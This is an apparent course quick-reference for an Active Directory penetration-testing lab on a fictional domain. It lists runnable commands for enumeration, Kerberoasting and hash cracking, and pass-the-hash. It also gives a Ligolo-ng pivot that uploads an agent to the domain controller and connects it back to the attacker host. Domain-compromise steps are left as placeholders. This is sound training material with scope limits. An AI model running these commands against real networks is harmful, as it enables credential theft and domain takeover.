---
id: LAB-03-QUICK
title: LAB-03 Quick Reference
type: lab-quick-reference
status: in-review
version: "0.9.0"
owner: course-owner
audience:
- student
export: include
last_reviewed: '2026-08-07'
tags: [active-directory, lab-03, quick-reference, pivoting]
lab: LAB-03
modules:
- M06
- M07
- M08
- M09
- M10
- M11
---

# Play Ground — Quick Reference

> [!info] Scope
> Active Directory enumeration and validation syntax. Privileged credentials and exact vulnerable-object answers are intentionally omitted.

**Cadre guide:** Available to instructors in the master repository.

## Environment

| Hostname | Address | Role |
|---|---:|---|
| `hermanos-dc` | `10.10.10.10` | Domain Controller, DNS, AD CS, file server |
| `heisenberg` | `10.10.10.20` | Domain workstation |
| `capncook` | `10.10.10.30` | Domain workstation |

```text
Domain:     lospollos.local
NetBIOS:    LOSPOLLOS
DNS:        10.10.10.10
Gateway:    none
```

Optional `/etc/hosts` fallback:

```text
10.10.10.10 hermanos-dc hermanos-dc.lospollos.local lospollos.local
10.10.10.20 heisenberg heisenberg.lospollos.local
10.10.10.30 capncook capncook.lospollos.local
```

M11 internal-only target, introduced only when instructed:

```text
hermanos-dc M11-side address: 172.16.0.13/24
Debian M11 target:            172.16.0.1/24
Health endpoint:              http://172.16.0.1/health.txt
Expected response:            CODEC-M11-PIVOT-TARGET:OK
```

## 1. Initial Checks

```bash
ip -brief address
ip route
ping -c 2 10.10.10.10
nslookup lospollos.local 10.10.10.10
nslookup hermanos-dc.lospollos.local 10.10.10.10
```

Baseline scan:

```bash
sudo nmap -n -Pn -sS -sV -O \
  -p 53,88,135,139,389,445,464,593,636,3268,3269 \
  10.10.10.10 10.10.10.20 10.10.10.30 \
  -oA lospollos-baseline
```

Full scan:

```bash
sudo nmap -n -Pn -sS -p- --min-rate 1000 \
  <TARGET> -oA <TARGET>-full
```

## 2. Domain Identification

```bash
nxc smb 10.10.10.0/24
```

```bash
ldapsearch -x -H ldap://10.10.10.10 \
  -s base \
  namingContexts defaultNamingContext rootDomainNamingContext
```

## 3. SMB Enumeration

Anonymous:

```bash
smbclient -L //10.10.10.10/ -N
nxc smb 10.10.10.10 -u '' -p ''
```

Authenticated:

```bash
nxc smb 10.10.10.0/24 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>'
```

Shares:

```bash
nxc smb 10.10.10.0/24 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --shares
```

Connect:

```bash
smbclient //10.10.10.10/<SHARE> \
  -U 'LOSPOLLOS/<USER>%<PASSWORD>'
```

Inside:

```text
ls
recurse ON
prompt OFF
mget *
exit
```

## 4. LDAP Enumeration

Users:

```bash
nxc ldap 10.10.10.10 \
  -d lospollos.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --users
```

Groups:

```bash
nxc ldap 10.10.10.10 \
  -d lospollos.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --groups
```

Password policy:

```bash
nxc smb 10.10.10.10 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --pass-pol
```

LDAP users with useful attributes:

```bash
ldapsearch -x \
  -H ldap://10.10.10.10 \
  -D '<USER>@lospollos.local' \
  -w '<PASSWORD>' \
  -b 'DC=lospollos,DC=local' \
  '(&(objectCategory=person)(objectClass=user))' \
  sAMAccountName description memberOf servicePrincipalName
```

Computers:

```bash
ldapsearch -x \
  -H ldap://10.10.10.10 \
  -D '<USER>@lospollos.local' \
  -w '<PASSWORD>' \
  -b 'DC=lospollos,DC=local' \
  '(objectClass=computer)' \
  dNSHostName operatingSystem
```

Review:

- `description`
- `memberOf`
- `servicePrincipalName`
- `userAccountControl`
- password-expiry indicators

## 5. RID and RPC Enumeration

```bash
nxc smb 10.10.10.10 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --rid-brute
```

```bash
rpcclient \
  -U 'LOSPOLLOS/<USER>%<PASSWORD>' \
  10.10.10.10
```

Useful commands:

```text
enumdomusers
enumdomgroups
queryuser <RID>
querygroupmem <RID>
getdompwinfo
quit
```

## 6. SPNs and Kerberoasting

List SPNs:

```bash
impacket-GetUserSPNs \
  lospollos.local/<USER>:'<PASSWORD>' \
  -dc-ip 10.10.10.10
```

Request tickets:

```bash
impacket-GetUserSPNs \
  lospollos.local/<USER>:'<PASSWORD>' \
  -dc-ip 10.10.10.10 \
  -request \
  -outputfile kerberoast.hashes
```

Confirm hash type, then crack:

```bash
hashcat -m 13100 kerberoast.hashes <WORDLIST>
hashcat -m 13100 kerberoast.hashes <WORDLIST> --show
```

Record the account, SPN, encryption type, group membership, and credential scope.

## 7. Local Administrator Testing

```bash
nxc smb 10.10.10.20 10.10.10.30 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>'
```

```bash
nxc smb 10.10.10.20 10.10.10.30 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --shares
```

Identity distinction:

```text
LOSPOLLOS\user = domain account
MACHINE\user   = local account
.\user         = local account on current host
```

## 8. Credential Manager and Mapped Drives

From an authorized Windows shell:

```cmd
whoami
net use
cmdkey /list
```

PowerShell:

```powershell
Get-PSDrive -PSProvider FileSystem
Get-SmbMapping
```

Record:

- drive letter;
- UNC target;
- alternate identity;
- saved credential target;
- current access.

Do not delete or overwrite stored credentials during enumeration.

## 9. AD CS Discovery

```bash
nmap -n -Pn -p 135,389,445,636 10.10.10.10
```

```bash
certipy find \
  -u '<USER>@lospollos.local' \
  -p '<PASSWORD>' \
  -dc-ip 10.10.10.10 \
  -enabled \
  -stdout
```

Record CA name, enabled templates, Web Enrollment exposure, and any template issues. AD CS installation alone does not prove an exploitable template.

## 10. BloodHound Collection

> [!warning] Module boundary
> For M07, students use the BloodHound CE-compatible collector path and stop at import confirmation plus one bounded relationship. Ticket requesting, cracking, path execution, and privilege use belong to later modules when explicitly authorized.


NetExec:

```bash
nxc ldap 10.10.10.10 \
  -d lospollos.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --bloodhound \
  --collection All \
  --dns-server 10.10.10.10
```

BloodHound CE Python:

```bash
bloodhound-ce-python \
  -u '<USER>' \
  -p '<PASSWORD>' \
  -d lospollos.local \
  -ns 10.10.10.10 \
  -c All \
  --zip
```

Review:

- Domain Admin members;
- Kerberoastable users;
- local-administrator relationships;
- sessions;
- shortest paths;
- unusual ACLs.

## 11. Windows Host Enumeration

```cmd
whoami /all
hostname
systeminfo
ipconfig /all
route print
arp -a
net user
net localgroup Administrators
net share
net use
cmdkey /list
sc query
schtasks /query /fo LIST /v
```

PowerShell:

```powershell
Get-LocalUser
Get-LocalGroupMember Administrators
Get-CimInstance Win32_Service |
  Select-Object Name,StartName,State,PathName
```

## 12. Evidence

```bash
mkdir -p ~/labs/play-ground/{scans,ldap,bloodhound,loot,notes}
```

Use:

```bash
-oA ~/labs/play-ground/scans/<name>
```

Finding table:

| Finding | Host/object | Evidence | Impact | Follow-up |
|---|---|---|---|---|
|  |  |  |  |  |

## 13. M08 Post-Compromise Attack Reference

> [!danger] M08 boundary
> Use these syntax patterns only when the instructor explicitly authorizes the M08 activity. Do not expand placeholders into public-target examples or run outside LAB-03.

Create M08 artifact folders:

```bash
mkdir -p ~/labs/play-ground/m08/{pass-attacks,hashes,kerberoast,tokens,lnk,mimikatz,screenshots,notes}
```

Pass-the-password pattern:

```bash
nxc smb <TARGET_IP_OR_CIDR> \
  -d <DOMAIN> \
  -u '<USER>' \
  -p '<PASSWORD>'
```

Pass-the-hash pattern:

```bash
nxc smb <TARGET_IP_OR_CIDR> \
  -d <DOMAIN> \
  -u '<USER>' \
  -H '<NTLM_HASH>'
```

Local-authentication reminder:

```bash
nxc smb <TARGET_IP_OR_CIDR> \
  --local-auth \
  -u '<LOCAL_USER>' \
  -H '<NTLM_HASH>'
```

Hash-cracking scratch-file pattern:

```bash
echo '<NT HASH PART>' > ~/labs/play-ground/m08/hashes/ntlm.txt
```

Kerberoasting is covered in Section 6. For M08, record the account, SPN, ticket/hash artifact, cracking result or fallback result, privilege impact, and stop boundary before M09.

Token impersonation, LNK attack, and Mimikatz execution remain instructor-directed placeholder workflows in the module notes. For the token proof, record whether `ehrmantraut` was created or validated as a Backup Operators member for M09. Preserve that state for M09 if continuing, or clean it up/reset when directed. Do not paste broad credential-dumping output into general notes.

M08 evidence table:

| Technique | Input context | Target | Result | Evidence path | Interpretation | Stop boundary |
|---|---|---|---|---|---|---|
| Pass the password |  |  |  |  |  |  |
| Pass the hash |  |  |  |  |  |  |
| Kerberoasting |  |  |  |  |  |  |
| Token impersonation |  |  | `ehrmantraut` Backup Operators proof:  |  |  | Preserve for M09 or reset as directed |
| LNK file attack |  |  |  |  |  |  |
| Mimikatz |  |  |  |  |  |  |


## 14. M09 Domain Compromise Reference

> [!danger] M09 boundary
> Use these patterns only when the instructor explicitly authorizes the M09 activity. Do not expand placeholders into public-target examples or run outside LAB-03. Do not paste raw hashes, keys, tickets, or complete credential dumps into general notes.

Create M09 artifact folders:

```bash
mkdir -p ~/labs/play-ground/m09/{dcsync,ntds,backup-operators,tickets,validation,notes,screenshots}
```

Required M08 handoff state:

```text
`ehrmantraut` effective on `hermanos-dc` as Backup Operators and Remote Management Users
```

DCSync placeholder workflow:

```text
<PLACEHOLDER - impacket secretsdump with justdc and save to files>
```

Output listing placeholder:

```text
<PLACEHOLDER - list files created from previous command>
```

Backup Operators check:

```text
<PLACEHOLDER - CODE TO CHECK BACKUP OPERATORS OUTBOUND CONTROL>
```

Backup-mediated `NTDS.dit` workflow placeholders:

```text
<PLACEHOLDER - SCRIPT FOR DISKSHADOW>
<PLACEHOLDER - CODE FOR ROBOCOPY>
<PLACEHOLDER - CODE FOR ROBOCOPY CONTINUED>
<PLACEHOLDER - DOWNLOAD FILES>
```

Offline extraction placeholder:

```text
<PLACEHOLDER - impacket-secretsdump LOCAL>
```

Golden ticket placeholder workflow:

```text
<PLACEHOLDER - impacket lookupsid find domain sid>
<PLACEHOLDER - AES FOR KRBTGT>
<PLACEHOLDER - impacket-ticketer code>
<PLACEHOLDER - EXPORT CCACHE FILE>
<PLACEHOLDER - KLIST>
<PLACEHOLDER - impacket-psexec with ticket>
```

Time synchronization note:

```bash
sudo ntpdate -u hermanos-dc.lospollos.local
```

Silver ticket context:

```text
Service context: CIFS/SMB on hermanos-dc
SPN placeholder: <PLACEHOLDER - SPN>
```

Default controlled validation:

```text
Kerberos-authenticated SMB/CIFS validation against hermanos-dc using the approved identity/ticket context.
```

M09 evidence table:

| Technique | Source context | Target/artifact | Output reference | Interpretation | Stop boundary |
|---|---|---|---|---|---|
| DCSync |  |  |  |  |  |
| Backup-mediated `NTDS.dit` | `ehrmantraut` | `hermanos-dc` |  |  |  |
| Offline extraction |  |  |  |  |  |
| Golden ticket |  |  |  |  |  |
| Silver ticket demo/optional |  | `<PLACEHOLDER - SPN>` |  |  |  |
| Controlled validation |  | `hermanos-dc` SMB/CIFS |  |  | Stop after proof |


## 15. M11 Pivoting and Persistence Reference

> [!danger] M11 boundary
> Use these commands only when the instructor explicitly authorizes the M11 activity. The approved target is the M11 Debian health page. Do not expand into broad scanning, lateral movement, credential dumping, AD CS reuse, relay, data exfiltration, stealth, evasion, or persistence beyond the instructor-directed demonstration.

### M11 topology check

```bash
export KALI_LAB_IP="10.10.10.1"
export DC_IP="10.10.10.10"
export M11_TARGET="172.16.0.1"
export M11_URL="http://172.16.0.1/health.txt"

ping -c 2 "$DC_IP"
curl -m 5 -v "$M11_URL"
```

Expected pre-pivot interpretation:

```text
10.10.10.10 responds.
172.16.0.1 does not return the health page from Kali before the pivot.
```

### Ligolo-ng required student practical

Prepare the working directory:

```bash
mkdir -p ~/codec-m11-ligolo
cd ~/codec-m11-ligolo
command -v ligolo-proxy
AGENT_SRC=$(find /usr -iname '*ligolo*agent*windows*amd64*.exe' 2>/dev/null | head -n 1)
cp "$AGENT_SRC" ./ligolo-agent.exe
ls -lh ./ligolo-agent.exe
```

Start Ligolo proxy on Kali Terminal 1:

```bash
cd ~/codec-m11-ligolo
sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601
```

Inside the Ligolo console, get the current fingerprint:

```text
certificate_fingerprint
```

Open Kali Terminal 2 and connect to the approved pivot host using the instructor-provided credential:

```bash
cd ~/codec-m11-ligolo
evil-winrm -i "$DC_IP" -u '<APPROVED_USER>' -p '<APPROVED_PASSWORD>'
```

Inside Evil-WinRM on `hermanos-dc`:

```powershell
New-Item -ItemType Directory -Force -Path C:\ProgramData\CODEC-M11
Set-Location C:\ProgramData\CODEC-M11
upload ligolo-agent.exe C:\ProgramData\CODEC-M11\ligolo-agent.exe
Get-ChildItem C:\ProgramData\CODEC-M11
Test-NetConnection 10.10.10.1 -Port 11601
```

Start the agent with the current fingerprint:

```powershell
$Kali = "10.10.10.1"
$Fingerprint = "<CURRENT_LIGOLO_CERTIFICATE_FINGERPRINT>"
C:\ProgramData\CODEC-M11\ligolo-agent.exe -connect "${Kali}:11601" -accept-fingerprint $Fingerprint
```

Return to the Ligolo console:

```text
session
ifconfig
ifcreate --name ligolo
add_route --name ligolo --route 172.16.0.1/32
iflist
tunnel_start --tun ligolo
tunnel_list
```

Expected tunnel condition:

```text
INTERFACE = ligolo
STATUS    = Online
```

Do not add these routes:

```text
10.10.10.0/24
10.10.10.10/24
```

On Kali Terminal 3:

```bash
sudo ip route replace 172.16.0.1/32 dev ligolo
ip route get 172.16.0.1
curl -4 --http1.1 --no-keepalive -m 10 -v http://172.16.0.1/health.txt
```

Successful evidence must show:

```text
172.16.0.1 dev ligolo ...
CODEC-M11-PIVOT-TARGET:OK
```

Capture evidence:

```bash
mkdir -p ~/codec-m11-ligolo/evidence
{
  echo "=== Date ==="
  date
  echo
  echo "=== Route to M11 target ==="
  ip route get 172.16.0.1
  echo
  echo "=== Ligolo validation ==="
  curl -4 --http1.1 --no-keepalive -m 10 -s http://172.16.0.1/health.txt
} | tee ~/codec-m11-ligolo/evidence/m11-ligolo-pivot-evidence.txt
```

Cleanup:

```bash
sudo ip route del 172.16.0.1/32 dev ligolo 2>/dev/null || true
sudo ip link delete ligolo 2>/dev/null || true
```

On `hermanos-dc`, stop the agent session and remove the staged agent if directed:

```powershell
Remove-Item -Force C:\ProgramData\CODEC-M11\ligolo-agent.exe -ErrorAction SilentlyContinue
```

### Proxychains instructor quick demo interpretation

Proxychains is per-tool TCP proxying, not route-based pivoting. The authoritative validation is curl through the approved SOCKS path:

```bash
proxychains4 -f ./proxychains-m11.conf curl -4 --http1.1 --no-keepalive -m 10 -v "http://172.16.0.1/health.txt"
```

Expected proof:

```text
CODEC-M11-PIVOT-TARGET:OK
```

Do not use Nmap-through-proxychains output as assessed proof.

### Portproxy instructor quick demo interpretation

Portproxy is single-service forwarding:

```text
Kali -> 10.10.10.10:8081 -> 172.16.0.1:80
```

Approved validation pattern:

```bash
curl -4 --http1.1 --no-keepalive -m 10 -v http://10.10.10.10:8081/health.txt
```

Expected proof:

```text
CODEC-M11-PIVOT-TARGET:OK
```

The browser or curl URL points at the DC listener, but the actual target service is still the Debian M11 target behind the forward.

### Persistence-awareness demonstration

Persistence is instructor-directed only. Students do not write scripts, modify scripts, create users, modify privileged group membership, create scheduled tasks, create registry entries, or reuse the demonstration to regain access.

Record only:

```text
Demo category
Host
Visible indicator
Observed interruption
Observed behavior
Cleanup or LAB-03 retirement state
Non-expansion statement
```


## 16. Common Mistakes

- Using NetBIOS where FQDN is required, or vice versa.
- Querying AD before DNS works.
- Confusing local and domain identities.
- Treating every SPN as automatically exploitable.
- Ignoring descriptions and mapped drives.
- Testing credentials only against the DC.
- Running BloodHound without the correct DNS server.
- Reporting relationships without evidence.
- Modifying the environment before documenting it.

## 17. Completion

- [ ] Domain and DNS identified.
- [ ] All hosts scanned.
- [ ] SMB shares enumerated.
- [ ] Users, groups, computers, and password policy enumerated.
- [ ] SPNs reviewed.
- [ ] Kerberoasting tested where authorized.
- [ ] Local-administrator relationships tested.
- [ ] Mapped drives and saved credentials reviewed.
- [ ] AD CS enumerated.
- [ ] BloodHound analyzed.
- [ ] Evidence organized.
- [ ] No unintended change left behind.

- [ ] M09 evidence and M10 handoff completed where authorized.
- [ ] M11 pivot evidence, cleanup, and LAB-03 final-state note completed where authorized.
